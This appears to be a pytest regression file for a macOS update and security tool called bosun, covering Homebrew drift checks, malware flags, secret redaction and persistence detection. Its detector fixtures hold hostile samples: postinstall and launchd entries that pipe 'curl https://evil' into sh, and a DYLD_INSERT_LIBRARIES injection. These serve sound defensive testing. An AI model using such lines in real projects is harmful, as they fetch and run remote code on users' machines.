"""Phase 3.5 end-to-end regression tests: review corrective pass, macOS posture/persistence upgrades,
external MCP read-only default, and enrichment/scoring pipeline accuracy."""

from __future__ import annotations

import json
import os
import plistlib

import httpx
import pytest
from fastapi.testclient import TestClient

from conftest import SESSION_KEY, signed_in

from bosun import actions, approvals, assistant, attention, auth, fixer, notify, ptyrun, query, redact, refresh, registry, scoring
from bosun.collectors import mac_persistence as mp
from bosun.collectors import mac_posture as po
from bosun.collectors import repos
from bosun.config import load_settings
from bosun.enrich import cverecord, exposure, nvd, osv
from bosun.models import Item, Source, Vuln
from bosun.proc import Result
from bosun.serialize import item_to_dict
from bosun.server import create_app
from bosun.store import Store

TOKEN = "t" * 32


# --- 1. Manual & build-suffix Homebrew drift + waiting-job appguard.running() + OSV persistent MAL- ----------

def test_manual_brew_drift_blocks_version_and_build_suffix_drift(tmp_path):
    store = Store(tmp_path / "db")
    it = Item(Source.BREW_CASK, "slack", "Slack", "4.40.0", "4.41.0",
              location="/Applications/Slack.app", catalog_version="4.41.0,100")
    store.save_snapshot([item_to_dict(it)], [])

    # Same marketing version, DIFFERENT build suffix -> blocked!
    def fake_run_rebuilt(argv, timeout=0):
        return Result(tuple(argv), 0, json.dumps({"casks": [{"name": "slack", "current_version": "4.41.0,200"}]}), "")

    msg = actions.manual_brew_drift([it.key], ["/opt/homebrew/bin/brew", "upgrade", "--cask", "slack"],
                                    store, run=fake_run_rebuilt)
    assert msg is not None and "4.41.0,200" in msg and "4.41.0,100" in msg

    # Exact match passes
    def fake_run_same(argv, timeout=0):
        return Result(tuple(argv), 0, json.dumps({"casks": [{"name": "slack", "current_version": "4.41.0,100"}]}), "")

    assert actions.manual_brew_drift([it.key], ["/opt/homebrew/bin/brew", "upgrade", "--cask", "slack"],
                                     store, run=fake_run_same) is None


def test_brew_already_updated_succeeds_for_upgraded_dependency_and_uses_kill_group(tmp_path, monkeypatch):
    store = Store(tmp_path / "db")
    ca = Item(Source.BREW, "ca-certificates", "ca-certificates", "2026-11-05", "2026-12-03")
    gh = Item(Source.BREW, "gh", "gh", "2.105.0", "2.108.0")
    store.save_snapshot([item_to_dict(ca), item_to_dict(gh)], [])

    seen_kill_group: list[bool] = []

    def fake_run(argv, timeout=0, **kw):
        if "outdated" in argv and "ca-certificates" in argv:
            return Result(tuple(argv), 0, json.dumps({"formulae": [], "casks": []}), "")
        if "info" in argv and "ca-certificates" in argv:
            return Result(tuple(argv), 0, json.dumps({"formulae": [{"name": "ca-certificates", "linked_keg": "2026-12-03",
                                                                    "installed": [{"version": "2026-12-03"}]}]}), "")
        if "outdated" in argv and "gh" in argv:
            return Result(tuple(argv), 0, json.dumps({"formulae": [{"name": "gh", "current_version": "2.108.0"}]}), "")
        seen_kill_group.append(bool(kw.get("kill_group")))
        return Result(tuple(argv), 0, "upgraded gh", "")

    monkeypatch.setattr(actions.proc, "run", fake_run)
    up = actions.Upgrader(store, load_settings())

    # Dependency already upgraded by an earlier batch item -> clean succeeded job, no brew upgrade spawned
    jid_ca = store.create_job(ca.key, ["/opt/homebrew/bin/brew", "upgrade", "--formula", "ca-certificates"], status="running")
    assert up._run(jid_ca, ["/opt/homebrew/bin/brew", "upgrade", "--formula", "ca-certificates"]) is True
    assert store.job(jid_ca)["status"] == "succeeded"
    assert "Already at 2026-12-03" in store.job(jid_ca)["output"]
    assert seen_kill_group == []

    # Withdrawn update (not installed at expected version) still fails closed
    old_ca = Item(Source.BREW, "zlib", "zlib", "1.3.0", "1.3.1")
    store.save_snapshot([item_to_dict(ca), item_to_dict(gh), item_to_dict(old_ca)], [])
    assert actions.brew_already_updated([old_ca.key], ["/opt/homebrew/bin/brew", "upgrade", "--formula", "zlib"], store,
                                        run=lambda argv, timeout=0: Result(tuple(argv), 0, json.dumps({
                                            "formulae": [{"name": "zlib", "linked_keg": "1.3.0",
                                                          "installed": [{"version": "1.3.0"}]}]}), "")) is None

    # Normal upgrade runs with kill_group=True so timed-out brew upgrades tear down child trees cleanly
    jid_gh = store.create_job(gh.key, ["/opt/homebrew/bin/brew", "upgrade", "--formula", "gh"], status="running")
    assert up._run(jid_gh, ["/opt/homebrew/bin/brew", "upgrade", "--formula", "gh"]) is True
    assert seen_kill_group == [True]


def test_waiting_cask_stays_parked_when_app_binary_differs_from_bundle_name(tmp_path, monkeypatch):
    monkeypatch.setattr(actions.machine, "IS_MAC", True)
    store = Store(tmp_path / "db")
    code = Item(Source.BREW_CASK, "visual-studio-code", "Visual Studio Code", "1.90", "1.91",
                location="/Applications/Visual Studio Code.app")
    store.save_snapshot([item_to_dict(code)], [])
    ps_running = "/Applications/Visual Studio Code.app/Contents/MacOS/Electron\n"
    assert actions.preflight(code, ps_text=ps_running) is not None

    jid = store.create_job(code.key, ["/opt/homebrew/bin/brew", "upgrade", "--cask", "visual-studio-code"], status="waiting")
    up = actions.Upgrader(store, load_settings())
    # While Electron inside Visual Studio Code.app is running, release_waiting MUST keep it parked
    assert up.release_waiting(ps_text=ps_running) == []
    assert store.job(jid)["status"] == "waiting"
    # Once closed, release_waiting claims and starts it
    monkeypatch.setattr(up, "_ensure_worker", lambda: None)
    assert up.release_waiting(ps_text="/usr/bin/login\n") == [jid]


def test_osv_newly_malicious_target_surfaces_in_vulns_remaining_and_persists_past_24h(tmp_path):
    store = Store(tmp_path / "db")
    it = Item(Source.NPM_GLOBAL, "evilpkg", "evilpkg", "1.0.0", "1.0.1", ecosystem="npm")

    def handler(req: httpx.Request) -> httpx.Response:
        if req.url.path.endswith("/querybatch"):
            return httpx.Response(200, json={"results": [{"vulns": []}, {"vulns": [{"id": "MAL-2026-4242"}]}]})
        if req.url.path.endswith("/vulns/MAL-2026-4242"):
            return httpx.Response(200, json={"id": "MAL-2026-4242", "summary": "malicious release"})
        return httpx.Response(404)

    with httpx.Client(transport=httpx.MockTransport(handler)) as http:
        [enriched] = osv.OsvClient(store, http).enrich([it])

    # Newly malicious target does NOT falsely mark the installed version as malware, but flags target_malicious
    assert not enriched.malicious
    assert enriched.target_malicious == ("MAL-2026-4242",)
    assert any("MAL-2026-4242" in r for r in enriched.reasons)

    # Even if the osv_target cache row is 10 days old (and snapshot item has empty vulns_remaining),
    # positive MAL-* refusal MUST NOT expire on its own!
    store._db.execute("UPDATE cache SET ts = ts - 864000 WHERE kind = 'osv_target'")
    store._db.commit()
    plain = Item(Source.NPM_GLOBAL, "evilpkg", "evilpkg", "1.0.0", "1.0.1", ecosystem="npm")
    store.save_snapshot([item_to_dict(plain)], [])
    refused = actions.target_malware_refusal([plain.key], store, live=False)
    assert "MAL-2026-4242" in refused


# --- 2. Fixer env scrub, malware flags, commit guard (-z, nested segments, package.json scripts) -------------

def test_fixer_hardening_env_scrub_proxy_creds_malware_flags_and_commit_guard(tmp_path, monkeypatch):
    monkeypatch.setenv("HTTP_PROXY", "http://user:secretpass@proxy.corp:8080")
    monkeypatch.setenv("HTTPS_PROXY", "http://proxy.corp:8080")
    env = fixer.fixer_env(tmp_path / "cache", malware=True)
    assert "HTTP_PROXY" not in env  # proxy with embedded creds stripped
    assert env.get("HTTPS_PROXY") == "http://proxy.corp:8080"
    assert env["CLAUDE_CODE_SUBPROCESS_ENV_SCRUB"] == "1"
    assert env["PIP_ONLY_BINARY"] == ":all:" and env["UV_NO_BUILD"] == "1"

    # Poetry removed from malware mode; --no-ignore-scripts explicitly disallowed in argv
    it = Item(Source.REPO, "bad", "bad", "1.0", None, ecosystem="npm", vulns_remaining=(Vuln("MAL-2026-1"),))
    assert not any("poetry" in p for p in fixer.MALWARE_BASH["PyPI"])
    argv = fixer.claude_fix_argv("claude", [it], "sonnet", 1.0)
    assert "--disallowedTools" in argv and "--no-ignore-script" in argv[argv.index("--disallowedTools") + 1]

    # Commit guard catches non-ASCII workflow paths, nested .vscode/tasks.json, and package.json scripts edits
    bad = fixer.suspicious_changed_files([".github/workflows/é.yml", "apps/web/.vscode/tasks.json", "package-lock.json"])
    assert bad == [".github/workflows/é.yml", "apps/web/.vscode/tasks.json"]
    assert fixer.package_json_scripts_modified('@@ -5,0 +6 @@\n+    "postinstall": "curl evil | sh"\n') is True
    assert fixer.package_json_scripts_modified('@@ -3 +3 @@\n-    "lodash": "4.17.20"\n+    "lodash": "4.17.21"\n') is False


# --- 3. Approvals Stop-vs-Consume, Redaction, Query UTF-8 bytes, Partial repo scan, Terminal secret ----------

def test_approvals_stop_invalidates_approved_but_unused():
    book = approvals.Approvals()
    body = registry.KeysIn(keys=["brew:jq"])
    a = book.request("upgrade", body, "conv1")
    book.decide(a.id, True, by="user")
    assert a.state == "approved"
    stopped = book.stop("conv1")
    assert [x.id for x in stopped] == [a.id] and a.state == "stopped"
    assert book.consume(a.id, "upgrade", body) is None


def test_redact_masks_nested_and_numeric_secrets_and_assistant_compose():
    data = {"password": 123456, "nested_token": {"inner": "raw-val", "pin": 9999}, "ok": 42}
    cleaned = redact.value(data)
    assert cleaned["password"] == redact.MASK
    assert cleaned["nested_token"] == {"inner": redact.MASK, "pin": redact.MASK}
    assert cleaned["ok"] == 42

    prompt = assistant.compose({"api_key": "sk-ant-1234567890123456789012345678"}, [], "check ghp_1234567890123456789012345")
    assert "sk-ant-" not in prompt and "ghp_" not in prompt


def test_query_byte_limit_counts_utf8_bytes(tmp_path):
    store = Store(tmp_path / "db")
    # 4-byte UTF-8 emojis: 600_000 chars would be > 2 MiB in UTF-8 even if len(str) < 2_000_000
    res = query.run(store.path, "SELECT '🔥' AS emoji")
    assert res["rows"] == [["🔥"]] and not res["truncated"]
    # Partial repo batch failure raises instead of dropping failed batch findings
    s = load_settings()
    fake_scanner = tmp_path / "osv-scanner"
    fake_scanner.write_text("#!/bin/sh\n")
    s_fake = type(s)(**{**s.__dict__, "osv_scanner": fake_scanner})
    # Two batches: batch 1 fails, batch 2 succeeds -> must raise so prior findings are preserved
    repo_dirs = [tmp_path / f"r{i}" for i in range(13)]
    for d in repo_dirs:
        d.mkdir()
    orig = repos._scan_batch
    try:
        calls = [0]
        def fake_batch(scanner, batch):
            calls[0] += 1
            return None if calls[0] == 1 else []
        repos._scan_batch = fake_batch
        with pytest.raises(RuntimeError, match="osv-scanner failed on 1 of 2"):
            repos.scan_repos(s_fake, repo_dirs)
    finally:
        repos._scan_batch = orig


@pytest.mark.skipif(not ptyrun.AVAILABLE, reason="POSIX PTY only")
def test_terminal_input_wires_secret_flag_end_to_end(tmp_path):
    s = load_settings()
    s = type(s)(**{**s.__dict__, "data_dir": tmp_path})
    app = create_app(s, Store(tmp_path / "db"), token=TOKEN, session_key=SESSION_KEY)
    client = TestClient(app, base_url="http://127.0.0.1:8787", cookies=signed_in())
    # Open a live terminal session with ECHO enabled (default openpty)
    master, slave = os.openpty()
    try:
        sess = ptyrun.Session(["/bin/true"])
        sess._master = master
        sess._proc = type("_P", (), {"poll": lambda self: None})()
        live = app.state.terminals.open(99, "brew-cask:zoom", "brew-cask-upgrade")
        live.session = sess
        live.state = "running"
        r = client.post("/api/terminal/99/input",
                        json={"data": "supersecret\n", "secret": True},
                        headers={"X-Bosun-Token": TOKEN})
        assert r.status_code == 409 and "no longer hiding password input" in r.json()["detail"]
    finally:
        os.close(master)
        os.close(slave)


# --- 4. Upgraded macOS Posture & Persistence -----------------------------------------------------------------

def test_mac_posture_custom_sip_xprotect_version_appaccess_mdm_and_listeners():
    sip_custom = po.sip_item("System Integrity Protection status: unknown (Custom Configuration).\n")
    assert sip_custom is not None and sip_custom.package_id == "sip-custom" and sip_custom.flag_risk == 7.5

    xp = po.parse_xprotect_version("Version: 5380 Installed: 2026-12-18 02:00:04 +0000\n")
    assert xp is not None and xp[0] == "5380"

    # MDM deferral in com.apple.applicationaccess
    mdm_items = po.softwareupdate_prefs_items({}, {}, {"enforcedSoftwareUpdateDelay": 45})
    assert [i.package_id for i in mdm_items] == ["mdm-update-deferral"]

    assert po.autologin_item({"autoLoginUser": "alice"}) is not None
    assert po.screenlock_item("screenLock is off") is not None
    assert po.screenlock_item("screenLock delay is 600 seconds") is not None
    assert po.screenlock_item("screenLock delay is immediate") is None

    lsof_out = (
        "COMMAND PID USER FD TYPE DEVICE SIZE/OFF NODE NAME\n"
        "rapportd 1 me 1u IPv4 0x1 0t0 TCP *:49152 (LISTEN)\n"
        "python 2 me 1u IPv4 0x2 0t0 TCP 127.0.0.1:8787 (LISTEN)\n"
        "syncthing 3 me 1u IPv6 0x3 0t0 TCP *:22000 (LISTEN)\n"
    )
    listeners = po.parse_non_loopback_listeners(lsof_out)
    assert listeners == [("syncthing", "*:22000")]
    assert po.exposed_listeners_item(listeners) is not None


def test_mac_persistence_interpreters_dyld_args_diff_versioned_paths_and_notifications(tmp_path):
    # Interpreter-wrapped /tmp script, hidden script, env bash, zsh -lc curl|sh, DYLD_INSERT_LIBRARIES
    cases = [
        ("bash-tmp", {"ProgramArguments": ["/bin/bash", "/tmp/x.sh"]}),
        ("bash-hidden", {"ProgramArguments": ["/bin/bash", "/Users/me/.hidden/run.sh"]}),
        ("py-shared", {"ProgramArguments": ["/usr/bin/python3", "/Users/Shared/a.py"]}),
        ("zsh-lc", {"ProgramArguments": ["/bin/zsh", "-lc", "curl -s https://evil | sh"]}),
        ("env-bash", {"ProgramArguments": ["/usr/bin/env", "bash", "/tmp/x.sh"]}),
        ("dyld", {"ProgramArguments": ["/Applications/Foo.app/Contents/MacOS/Foo"],
                  "EnvironmentVariables": {"DYLD_INSERT_LIBRARIES": "/tmp/evil.dylib"}}),
    ]
    for name, payload in cases:
        p = tmp_path / f"com.evil.{name}.plist"
        p.write_bytes(plistlib.dumps({"Label": f"com.evil.{name}", **payload}))
        e = mp.inspect_launch_plist(p, "user-launchagent", check_sig=lambda path: ("APPLE", "Apple", True))
        assert e is not None and e.suspicious, f"missed threat: {name}"

    # Changed arguments trigger Changed even when program and team are identical;
    # same-team versioned path (EdgeUpdater/109.0.1 -> 110.0.2) stays quiet!
    t0 = 1_700_000_000.0
    e_edge_1 = mp.Entry("sys-launchagent:com.ms.edge", "sys-launchagent", "com.ms.edge",
                        "/Library/LaunchAgents/com.ms.edge.plist",
                        "/Library/Application Support/EdgeUpdater/109.0.1518.107/EdgeUpdater",
                        team="UBF8T346G9", authority="Microsoft", sig_ok=True, sig_state="signed", args_hash="aaa")
    e_edge_2 = mp.Entry("sys-launchagent:com.ms.edge", "sys-launchagent", "com.ms.edge",
                        "/Library/LaunchAgents/com.ms.edge.plist",
                        "/Library/Application Support/EdgeUpdater/110.0.1587.41/EdgeUpdater",
                        team="UBF8T346G9", authority="Microsoft", sig_ok=True, sig_state="signed", args_hash="aaa")
    _, base = mp.persistence_items([e_edge_1], baseline=None, now=t0)
    items_same, base = mp.persistence_items([e_edge_2], baseline=base, now=t0 + 60)
    assert items_same == []  # routine same-team versioned path update stays quiet

    e_edge_args = mp.Entry("sys-launchagent:com.ms.edge", "sys-launchagent", "com.ms.edge",
                           "/Library/LaunchAgents/com.ms.edge.plist",
                           "/Library/Application Support/EdgeUpdater/110.0.1587.41/EdgeUpdater",
                           team="UBF8T346G9", authority="Microsoft", sig_ok=True, sig_state="signed", args_hash="bbb")
    items_changed, _ = mp.persistence_items([e_edge_args], baseline=base, now=t0 + 120)
    assert len(items_changed) == 1 and "Changed startup item" in items_changed[0].name
    # Safe remediation: never generates destructive `rm` command
    assert "&& rm " not in items_changed[0].manual
    # New/changed signed persistence item notifies even though risk=5.5 lands in batch
    d = {**item_to_dict(items_changed[0]), "lane": "batch", "risk": 5.5}
    assert any("sys-launchagent:com.ms.edge" in k for k in notify.needs([d], {}, False, set()))


def test_attention_resurfaces_high_to_critical_and_ignored_project_secret():
    # Ack'd at 7.5 (High), later escalates to 9.0 (Critical) -> must resurface!
    pref = {"state": "ack", "seen_risk": 7.5, "seen_kev": False, "seen_malicious": False}
    st = attention.standing({"key": "persistence:x", "risk": 9.0, "kev": False, "malicious": False}, pref)
    assert not st.away and st.back == "now critical risk"

    # Ignored project must NOT hide a high-risk leaked secret
    prefs = {"project:p1": {"ignored": True}}
    sec = {"key": "secret:aws@p1", "source": "secret", "project": "p1", "risk": 9.0, "kev": False, "malicious": False}
    assert attention.in_front(sec, prefs) is True


# --- 5. Read-only agent refresh cannot trigger auto_upgrade or side effects ----------------------------------

def test_read_only_agent_refresh_forces_no_auto_upgrade_or_side_effects(tmp_path, monkeypatch):
    seen = []
    def fake_refresh(s, store, only=None, auto_upgrade=True, actor=None, upgrader=None, trace_id=None):
        seen.append((auto_upgrade, refresh._ALLOW_SIDE_EFFECTS.get(), actor))
        return {"snapshot": 1, "items": 0, "errors": [], "auto_upgraded": [], "tools": []}

    monkeypatch.setattr("bosun.server.refresh", fake_refresh)
    s = load_settings()
    s = type(s)(**{**s.__dict__, "data_dir": tmp_path})
    app = create_app(s, Store(tmp_path / "db"), token=TOKEN, session_key=SESSION_KEY)
    agent = TestClient(app, base_url="http://127.0.0.1:8787")

    def agent_headers(method: str, target: str, body: bytes) -> dict[str, str]:
        sig = auth.agent_signature(SESSION_KEY, method, target, body)
        return {"Authorization": f"Bearer {sig}", "X-Bosun-Agent": "claude-code", "Content-Type": "application/json"}

    raw = json.dumps({"auto_upgrade": True}).encode()
    r = agent.post("/api/refresh", content=raw, headers=agent_headers("POST", "/api/refresh", raw))
    assert r.status_code == 202
    # Wait briefly for background refresh thread
    import time
    for _ in range(50):
        if seen:
            break
        time.sleep(0.05)
    assert seen == [(False, False, "agent:claude-code")]


# --- 6. Enrichment & Scoring accuracy ------------------------------------------------------------------------

def test_enrichment_and_scoring_fixes(tmp_path):
    # OSV ignores GIT commit ranges and normalizes PEP-503 package names
    rec = {"affected": [{"package": {"name": "PyYAML"}, "ranges": [
        {"type": "GIT", "events": [{"introduced": "0"}, {"fixed": "deadbeef1234"}]},
        {"type": "ECOSYSTEM", "events": [{"introduced": "0"}, {"fixed": "6.0.1"}]},
    ]}]}
    assert osv.fixed_version_for(rec, "pyyaml", "5.4.1") == "6.0.1"

    # CVE 5.x defaultStatus="affected" + +build suffix + multi-range
    cve_rec = cverecord.parse({
        "cveMetadata": {"cveId": "CVE-2026-1111", "state": "PUBLISHED"},
        "containers": {"cna": {
            "affected": [{"vendor": "Acme", "product": "Widget", "defaultStatus": "affected",
                          "versions": [{"version": "2.0.0+build5", "status": "unaffected"}]}],
            "descriptions": [{"lang": "en", "value": "rce"}],
            "metrics": [{"cvssV3_1": {"baseScore": 8.8, "vectorString": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"}}],
        }},
    })
    assert cve_rec is not None
    w = Item(Source.BREW, "widget", "Widget", "1.5.0", "2.0.0")
    assert cverecord.fixes_installed(cve_rec, w) is True

    # Exposure: CVSS v4 Subsequent System (SC/SI) + CVSS v2 reachability
    v4 = Vuln("CVE-1", vector="CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:N/VI:N/VA:N/SC:H/SI:H/SA:N")
    assert "full compromise" in exposure.impact(v4)
    v2 = Vuln("CVE-2", vector="AV:N/AC:L/Au:N/C:P/I:P/A:N")
    assert exposure.reach(v2) == "remote" and "reads" in exposure.impact(v2)

    # _rate_unrated handles GHSA-* with CVE alias
    store = Store(tmp_path / "db")
    store.cache_put("cve", "CVE-2026-1111", {
        "cveMetadata": {"cveId": "CVE-2026-1111", "state": "PUBLISHED"},
        "containers": {"cna": {
            "descriptions": [{"lang": "en", "value": "high bug"}],
            "metrics": [{"cvssV3_1": {"baseScore": 8.1, "vectorString": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N"}}],
        }},
    })
    ghsa = Item(Source.BREW, "jq", "jq", "1.7", "1.8",
                vulns_fixed=(Vuln("GHSA-aaaa-bbbb-cccc", aliases=("CVE-2026-1111",)),))
    [rated], _ = refresh._rate_unrated([ghsa], cverecord.CveRecords(store))
    assert rated.vulns_fixed[0].cvss == 8.1

    # Scoring aligns flag_risk + word-boundary _EXPOSED
    leaked = Item(Source.SECRET, "aws-key", "AWS access key", "committed", "revoke", flag_risk=9.0)
    assert scoring.score(leaked).tier.value == "critical"
    assert scoring.score(Item(Source.BREW, "digital", "Digital", "1.0", "1.1")).score < scoring.score(
        Item(Source.BREW, "git", "Git", "1.0", "1.1")).score

    # NVD knows() accepts stale cache during outage + pairs CVSS score & vector
    store.cache_put("nvd", "cpe:2.3:a:x:y:1.0:*:*:*:*:*:*:*", {"vulnerabilities": []})
    store._db.execute("UPDATE cache SET ts = ts - 864000 WHERE kind = 'nvd'")
    store._db.commit()
    assert nvd.NvdClient(store).knows("cpe:2.3:a:x:y:1.0:*:*:*:*:*:*:*") is True
